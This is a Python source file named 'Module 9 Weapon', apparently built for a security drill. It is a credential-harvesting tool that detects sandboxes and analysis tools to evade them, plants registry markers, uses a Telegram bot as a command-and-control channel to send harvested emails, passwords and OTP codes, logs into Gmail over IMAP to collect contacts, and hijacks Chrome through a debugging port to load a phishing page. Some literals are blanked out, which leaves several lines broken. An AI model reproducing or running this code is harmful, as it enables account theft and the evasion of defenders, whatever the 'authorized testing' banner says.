   

import os
import sys
import time
import json
import base64
import socket
import ctypes
import logging
import asyncio
import winreg
import hashlib
import secrets
import subprocess
from datetime import datetime
from pathlib import Path

                                                                              
                             
                                                                              

DEBUG_LOG = r"C:\ProgramData\drill_debug.log"
REGISTRY_PATH = r"SOFTWARE\Drill\Phase9"

                                                        
BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
CHAT_ID = os.environ.get("TELEGRAM_CHAT_ID", "")

                                                       
GMAIL_USER = os.environ.get("GMAIL_USER", "")
GMAIL_PASS = os.environ.get("GMAIL_PASS", "")

                    
PROXY_URL = "http://localhost:8081"
PHISH_URL = f"{PROXY_URL}/phish/gmail?campaign=module9"

                      
CHROME_PATH = r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe"

                                                       
def load_config():
    global BOT_TOKEN, CHAT_ID, GMAIL_USER, GMAIL_PASS
    config_path = Path("campaign_config.json")
    if config_path.exists():
        try:
            with open(config_path) as f:
                config = json.load(f)
                if not BOT_TOKEN:
                    BOT_TOKEN = config.get("telegram_token", "")
                if not CHAT_ID:
                    CHAT_ID = config.get("telegram_chat_id", "")
        except:
            pass

                                                                              
               
                                                                              

def setup_logging():
                                                     
    log_format = '%(asctime)s [WEAPON] %(message)s'
    
                                 
    log_dir = os.path.dirname(DEBUG_LOG)
    if not os.path.exists(log_dir):
        os.makedirs(log_dir, exist_ok=True)
    
    logging.basicConfig(
        level=logging.INFO,
        format=log_format,
        handlers=[
            logging.FileHandler(DEBUG_LOG, mode='a'),
            logging.StreamHandler(sys.stdout)
        ]
    )

def log(msg):
                                   
    logging.info(msg)

                                                                              
                    
                                                                              

class AntiAnalysisGate:
           
    
    SANDBOX_INDICATORS = [
                , "VIRTUAL", "VBOX", "QEMU", "XEN", "HYPER-V",
                 , "LAB", "TEST", "DEBUG", "WIRESHARK", "FIDDLER",
                 , "PROCESS", "OLLYDBG", "IDA", "X64DBG"
    ]
    
    def __init__(self):
        self.is_sandbox = False
        self.evasion_mode = False
        
    def check_environment(self):
                                                    
        checks_passed = 0
        total_checks = 0
        
                                
        total_checks += 1
        computer_name = socket.gethostname().upper()
        for indicator in self.SANDBOX_INDICATORS:
            if indicator in computer_name:
                log(f"[ANTI-ANALYSIS] Sandbox indicator in hostname: {indicator}")
                self.is_sandbox = True
                break
        else:
            checks_passed += 1
        
                           
        total_checks += 1
        username = os.environ.get("USERNAME", "").upper()
        for indicator in self.SANDBOX_INDICATORS:
            if indicator in username:
                log(f"[ANTI-ANALYSIS] Sandbox indicator in username: {indicator}")
                self.is_sandbox = True
                break
        else:
            checks_passed += 1
        
                                                  
        total_checks += 1
        suspicious_processes = ["wireshark", "procmon", "procmon64", "fiddler", 
                                        , "ida64", "ida", "x96dbg", "x64dbg",
                                              , "tcpview"]
        try:
            output = subprocess.check_output(
                ["tasklist", "/FO", "CSV"], 
                stderr=subprocess.DEVNULL,
                creationflags=subprocess.CREATE_NO_WINDOW
            ).decode().lower()
            for proc in suspicious_processes:
                if proc in output:
                    log(f"[ANTI-ANALYSIS] Suspicious process detected: {proc}")
                    self.is_sandbox = True
                    break
            else:
                checks_passed += 1
        except:
            checks_passed += 1
        
                                                 
        total_checks += 1
        try:
            import ctypes
            mem_status = ctypes.c_ulonglong()
            if ctypes.windll.kernel32.GetPhysicallyInstalledSystemMemory(ctypes.byref(mem_status)):
                memory_gb = mem_status.value / 1024 / 1024
                if memory_gb < 2:
                    log(f"[ANTI-ANALYSIS] Low memory detected: {memory_gb:.1f}GB")
                    self.is_sandbox = True
                else:
                    checks_passed += 1
            else:
                checks_passed += 1
        except:
            checks_passed += 1
        
                                                                            
        threshold = total_checks * 0.5
        if self.is_sandbox or checks_passed < threshold:
            self.evasion_mode = True
            log(f"[ANTI-ANALYSIS] EVASION MODE ACTIVATED - {checks_passed}/{total_checks} checks passed")
            return False
        
        log(f"[ANTI-ANALYSIS] Environment clean - {checks_passed}/{total_checks} checks passed")
        return True
    
    def get_delay(self):
                                            
        if self.evasion_mode:
            return 300                                  
        return 0

                                                                              
                              
                                                                              

class RegistryArtifact:
           
    
    def __init__(self):
        self.deployed = False
        
    def deploy(self):
                                                              
        try:
                                             
            with winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, REGISTRY_PATH) as key:
                winreg.SetValueEx(key, "Status", 0, winreg.REG_SZ, "INITIATED")
                winreg.SetValueEx(key, "Timestamp", 0, winreg.REG_SZ, 
                                 datetime.now().isoformat())
                winreg.SetValueEx(key, "Host", 0, winreg.REG_SZ, socket.gethostname())
                winreg.SetValueEx(key, "Version", 0, winreg.REG_SZ, "9.0.1")
            self.deployed = True
            log(f"[+] Registry artifact deployed: HKLM\\{REGISTRY_PATH}")
            return True
        except PermissionError:
            log("[!] HKLM access denied, falling back to HKCU")
            try:
                                  
                with winreg.CreateKey(winreg.HKEY_CURRENT_USER, REGISTRY_PATH) as key:
                    winreg.SetValueEx(key, "Status", 0, winreg.REG_SZ, "INITIATED")
                    winreg.SetValueEx(key, "Timestamp", 0, winreg.REG_SZ,
                                     datetime.now().isoformat())
                self.deployed = True
                log(f"[+] Registry artifact deployed: HKCU\\{REGISTRY_PATH}")
                return True
            except Exception as e:
                log(f"[!] Registry deployment failed: {e}")
                return False
        except Exception as e:
            log(f"[!] Registry deployment failed: {e}")
            return False
    
    def update_status(self, status, additional_data=None):
                                              
        try:
                            
            try:
                with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, REGISTRY_PATH, 0, winreg.KEY_WRITE) as key:
                    winreg.SetValueEx(key, "Status", 0, winreg.REG_SZ, status)
                    if additional_data:
                        for k, v in additional_data.items():
                            try:
                                winreg.SetValueEx(key, k, 0, winreg.REG_SZ, str(v))
                            except:
                                pass
                    return True
            except PermissionError:
                                  
                with winreg.OpenKey(winreg.HKEY_CURRENT_USER, REGISTRY_PATH, 0, winreg.KEY_WRITE) as key:
                    winreg.SetValueEx(key, "Status", 0, winreg.REG_SZ, status)
                    if additional_data:
                        for k, v in additional_data.items():
                            try:
                                winreg.SetValueEx(key, k, 0, winreg.REG_SZ, str(v))
                            except:
                                pass
                    return True
        except Exception as e:
            log(f"[!] Registry update failed: {e}")
            return False
    
    def mark_complete(self):
                                                          
        try:
                            
            try:
                with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, REGISTRY_PATH, 0, winreg.KEY_WRITE) as key:
                    winreg.SetValueEx(key, "Status", 0, winreg.REG_SZ, "COMPLETE")
                    winreg.SetValueEx(key, "WeaponStatus", 0, winreg.REG_SZ, "HARVEST_EXFILTRATED")
                    winreg.SetValueEx(key, "CompletionTime", 0, winreg.REG_SZ, datetime.now().isoformat())
                    return True
            except PermissionError:
                                  
                with winreg.OpenKey(winreg.HKEY_CURRENT_USER, REGISTRY_PATH, 0, winreg.KEY_WRITE) as key:
                    winreg.SetValueEx(key, "Status", 0, winreg.REG_SZ, "COMPLETE")
                    winreg.SetValueEx(key, "WeaponStatus", 0, winreg.REG_SZ, "HARVEST_EXFILTRATED")
                    winreg.SetValueEx(key, "CompletionTime", 0, winreg.REG_SZ, datetime.now().isoformat())
                    return True
        except Exception as e:
            log(f"[!] Registry mark_complete failed: {e}")
            return False

                                                                              
                          
                                                                              

class TelegramC2:
           
    
    def __init__(self, bot_token, chat_id):
        self.bot_token = bot_token
        self.chat_id = chat_id
        self.api_url = f"https://api.telegram.org/bot{bot_token}"
        
    def send_message(self, text, parse_mode="HTML"):
                                          
        import urllib.request
        import urllib.error
        
        if not self.bot_token or not self.chat_id:
            log("[!] Telegram credentials not configured")
            return None
            
        payload = {
                     : self.chat_id,
                  : text,
                        : parse_mode
        }
        
        try:
            data = json.dumps(payload).encode('utf-8')
            req = urllib.request.Request(
                f"{self.api_url}/sendMessage",
                data=data,
                headers={"Content-Type": "application/json"}
            )
            
            with urllib.request.urlopen(req, timeout=15) as response:
                result = json.loads(response.read().decode('utf-8'))
                
            if result.get("ok"):
                log(f"[+] Telegram response: {json.dumps(result)}")
                return result
            else:
                log(f"[!] Telegram response missing 'ok': {result}")
                return None
                
        except urllib.error.URLError as e:
            log(f"[!] Telegram connection failed: {e}")
            return None
        except Exception as e:
            log(f"[!] Telegram send failed: {e}")
            return None
    
    def send_credential_harvest(self, email, password, otp="N/A", cookies="N/A", source="GMAIL"):
                                               
        ip = socket.gethostbyname(socket.gethostname()) if socket.gethostname() else "127.0.0.1"
        ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36"
        
                                      
        ck = cookies if len(cookies) <= 300 else cookies[:300] + "......"
        
        message = (
            f"<b>🛑 CREDENTIAL HARVEST - {source.upper()}</b>\n"
            f"__________________\n\n"
            f"<b>📧 Email:</b> <code>{email}</code>\n"
            f"<b>🔑 Pass:</b> <code>{password}</code>\n"
            f"<b>📱 OTP:</b> <code>{otp}</code>\n\n"
            f"<b>🌐 IP:</b> {ip}\n"
            f"<b>🖥️ Host:</b> {socket.gethostname()}\n"
            f"<b>🆔 UA:</b> {ua[:64]}\n\n"
            f"<b>📊 Status:</b> HARVEST_EXFILTRATED"
        )
        
        return self.send_message(message)
    
    def send_victory_beacon(self, status="COMPLETE"):
                                              
        message = (
            f"<b>✅ MODULE 9 OPERATION COMPLETE</b>\n\n"
            f"<b>🎯 Host:</b> {socket.gethostname()}\n"
            f"<b>🔧 Technique:</b> Origin Hijack + IMAP Harvest\n"
            f"<b>📊 Status:</b> {status}\n\n"
            f"<b>⏰ Time:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        )
        
        return self.send_message(message)
    
    def test_connection(self):
                                          
        result = self.send_message("<b>🔗 C2 Connection Test</b>\n\nSystem online.")
        return result is not None and result.get("ok")

                                                                              
                      
                                                                              

class GmailIMAPHarvester:
           
    
    def __init__(self, email, password):
        self.email = email
        self.password = password
        self.harvested_emails = []
        
    def test_imap_login(self):
                                                        
        import imaplib
        
        try:
            log(f"[*] Testing IMAP login for: {self.email}")
            
                                   
            mail = imaplib.IMAP4_SSL("imap.gmail.com", timeout=15)
            mail.login(self.email, self.password)
            
                          
            mail.select("inbox")
            
                                                        
            status, messages = mail.search(None, "RECENT")
            
            if status == "OK":
                email_ids = messages[0].split()
                unique_senders = set()
                
                                                                           
                for email_id in email_ids[:10]:
                    try:
                        status, msg_data = mail.fetch(email_id, "(RFC822.HEADER)")
                        if status == "OK":
                            for response in msg_data:
                                if isinstance(response, tuple):
                                    header = response[1].decode('utf-8', errors='ignore')
                                                        
                                    for line in header.split('\n'):
                                        if line.lower().startswith('from:'):
                                            sender = line.split(':', 1)[1].strip()
                                                                   
                                            import re
                                            email_match = re.search(r'[\w\.-]+@[\w\.-]+\.\w+', sender)
                                            if email_match:
                                                unique_senders.add(email_match.group())
                                    break
                    except:
                        continue
                
                self.harvested_emails = list(unique_senders)
                mail.close()
                mail.logout()
                
                log(f"[+] Gmail IMAP login successful")
                log(f"[+] Harvested {len(self.harvested_emails)} unique emails")
                return True
            else:
                mail.logout()
                log("[!] IMAP search failed")
                return False
                
        except imaplib.IMAP4.error as e:
            log(f"[!] Gmail login failed: {e}")
            return False
        except Exception as e:
            log(f"[!] IMAP connection failed: {e}")
            return False
    
    def get_harvest_report(self):
                                      
        return {
                   : self.email,
                           : True,
                             : len(self.harvested_emails),
                              : self.harvested_emails[:5]                   
        }

                                                                              
                             
                                                                              

class BrowserHijack:
                                                      
    
    def __init__(self, chrome_path=None):
        self.chrome_path = chrome_path or CHROME_PATH
        self.process = None
        
    def kill_existing_chrome(self):
                                             
        try:
            subprocess.run(
                ["taskkill", "/F", "/IM", "chrome.exe", "/T"],
                capture_output=True,
                creationflags=subprocess.CREATE_NO_WINDOW
            )
        except:
            pass
    
    def launch_chrome(self, url):
                                                                    
        self.kill_existing_chrome()
        
        user_data = os.path.join(os.environ.get("TEMP", ""), "drill_prof")
        if not os.path.exists(user_data):
            os.makedirs(user_data, exist_ok=True)
        
        chrome_cmd = [
            self.chrome_path,
                                          ,
            f"--user-data-dir={user_data}",
                            ,
                                        ,
                                                           ,
                                     ,
                           ,
            url
        ]
        
        try:
            self.process = subprocess.Popen(
                chrome_cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                creationflags=subprocess.CREATE_NO_WINDOW
            )
            log(f"[+] Chrome launched with debugging port 9222")
            return True
        except Exception as e:
            log(f"[!] Chrome launch failed: {e}")
            return False
    
    def cleanup(self):
                                      
        if self.process:
            try:
                self.process.terminate()
            except:
                pass

                                                                              
                    
                                                                              

class Module9Weapon:
           
    
    def __init__(self):
        self.anti_analysis = AntiAnalysisGate()
        self.registry = RegistryArtifact()
        self.c2 = None
        self.harvester = None
        self.browser = BrowserHijack()
        self.success = False
        
    def initialize(self):
                                       
        setup_logging()
        load_config()
        
        log("=" * 60)
        log("MODULE 9 WEAPON - INITIALIZING")
        log("=" * 60)
        log(f"[*] Host: {socket.gethostname()}")
        log(f"[*] User: {os.environ.get('USERNAME', 'Unknown')}")
        log(f"[*] Time: {datetime.now().isoformat()}")
        
                                    
        try:
            is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
            log(f"[*] Admin privileges: {'YES' if is_admin else 'NO'}")
        except:
            is_admin = False
            log("[!] Could not determine admin privileges")
        
        return is_admin
    
    def run(self):
                                                   
                             
        is_admin = self.initialize()
        
                                     
        log("\n" + "=" * 60)
        log("PHASE 1: ANTI-ANALYSIS GATE")
        log("=" * 60)
        
        if not self.anti_analysis.check_environment():
            log("[!] Sandbox detected - entering evasion mode")
            delay = self.anti_analysis.get_delay()
            log(f"[*] Sleeping for {delay} seconds...")
            time.sleep(delay)
                                                
        
                                            
        log("\n" + "=" * 60)
        log("PHASE 2: REGISTRY ARTIFACT DEPLOYMENT")
        log("=" * 60)
        
        if not self.registry.deploy():
            log("[!] Registry deployment failed - continuing anyway")
        
                                
        log("\n" + "=" * 60)
        log("PHASE 3: C2 INITIALIZATION")
        log("=" * 60)
        
        if not BOT_TOKEN or not CHAT_ID:
            log("[!] Telegram C2 not configured - cannot proceed")
            log("[*] Set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID environment variables")
            self.registry.update_status("FAILED", {"Error": "No C2 credentials"})
            return False
        
        self.c2 = TelegramC2(BOT_TOKEN, CHAT_ID)
        
        if not self.c2.test_connection():
            log("[!] C2 connection test failed")
            self.registry.update_status("FAILED", {"Error": "C2 unreachable"})
            return False
        
        log("[+] C2 connection verified")
        
                                        
        log("\n" + "=" * 60)
        log("PHASE 4: GMAIL IMAP HARVESTING")
        log("=" * 60)
        
        if not GMAIL_USER or not GMAIL_PASS:
            log("[!] Gmail credentials not configured")
            log("[*] Set GMAIL_USER and GMAIL_PASS environment variables")
            self.registry.update_status("PARTIAL", {"Warning": "No Gmail credentials"})
        else:
            self.harvester = GmailIMAPHarvester(GMAIL_USER, GMAIL_PASS)
            
            if self.harvester.test_imap_login():
                report = self.harvester.get_harvest_report()
                log(f"[+] Harvest report: {json.dumps(report)}")
                
                                           
                if self.harvester.harvested_emails:
                    self.c2.send_credential_harvest(
                        email=GMAIL_USER,
                        password="***REDACTED***",                              
                        source="GMAIL_IMAP",
                        cookies="N/A"
                    )
            else:
                log("[!] IMAP harvest failed")
                self.registry.update_status("PARTIAL", {"Warning": "IMAP failed"})
        
                                                
        log("\n" + "=" * 60)
        log("PHASE 5: BROWSER HIJACK & LIVE HARVEST")
        log("=" * 60)
        
        try:
            import asyncio
            from playwright.async_api import async_playwright
            
            log("[*] Attempting browser hijack with Playwright")
            
            if self.browser.launch_chrome(PHISH_URL):
                time.sleep(5)                            
                
                async def execute_hijack():
                    try:
                        async with async_playwright() as p:
                            browser = await p.chromium.connect_over_cdp("http://localhost:9222")
                            context = browser.contexts[0]
                            page = context.pages[0] if context.pages else await context.new_page()
                            
                                                
                            await page.wait_for_load_state("networkidle", timeout=30000)
                            await asyncio.sleep(10)
                            
                                                                    
                            content = await page.content()
                            if "gmail" in content.lower() or "google" in content.lower():
                                log("[+] Page loaded successfully")
                                self.success = True
                            else:
                                log("[!] Page content unexpected")
                            
                            await browser.close()
                    except Exception as e:
                        log(f"[!] Playwright hijack failed: {e}")
                
                asyncio.run(execute_hijack())
        except ImportError:
            log("[!] Playwright not installed - skipping browser hijack")
        except Exception as e:
            log(f"[!] Browser hijack failed: {e}")
        
                                                
        log("\n" + "=" * 60)
        log("PHASE 6: VICTORY BEACON & WATCHER LOCK")
        log("=" * 60)
        
        if self.success:
                                                    
            self.registry.mark_complete()
            
                                 
            self.c2.send_victory_beacon("COMPLETE")
            
            log("[+] WATCHER TRIGGER CONDITIONS MET")
            log("[+] All IOC deployed successfully")
            log("[+] Operation complete - awaiting watcher lock")
        else:
            self.registry.update_status("PARTIAL_COMPLETE", {
                         : "Some phases failed"
            })
            log("[!] Operation completed with warnings")
            log("[*] Watcher may not lock due to incomplete execution")
        
                 
        self.browser.cleanup()
        
        log("\n" + "=" * 60)
        log("MODULE 9 WEAPON - EXECUTION COMPLETE")
        log("=" * 60)
        
        return self.success

                                                                              
             
                                                                              

if __name__ == "__main__":
    print("=" * 60)
    print("MODULE 9 WEAPON - Adversary-Grade Harvesting Engine")
    print("=" * 60)
    print()
    print("⚠️  WARNING: This tool is for authorized security testing only.")
    print("⚠️  Ensure you have proper authorization before execution.")
    print()
    
                            
    if not ctypes.windll.shell32.IsUserAnAdmin():
        print("[!] ERROR: This tool requires Administrator privileges.")
        print("[!] Please run as Administrator for full functionality.")
        print()
        response = input("Continue without admin rights? (y/N): ")
        if response.lower() != 'y':
            print("[*] Exiting...")
            sys.exit(1)
    
                    
    weapon = Module9Weapon()
    success = weapon.run()
    
    if success:
        print("\n[+] Operation completed successfully!")
        print("[+] Check debug log: C:\\ProgramData\\drill_debug.log")
        print("[+] Watcher should lock within 30-60 seconds.")
    else:
        print("\n[!] Operation completed with errors.")
        print("[!] Check debug log for details.")
    
    sys.exit(0 if success else 1)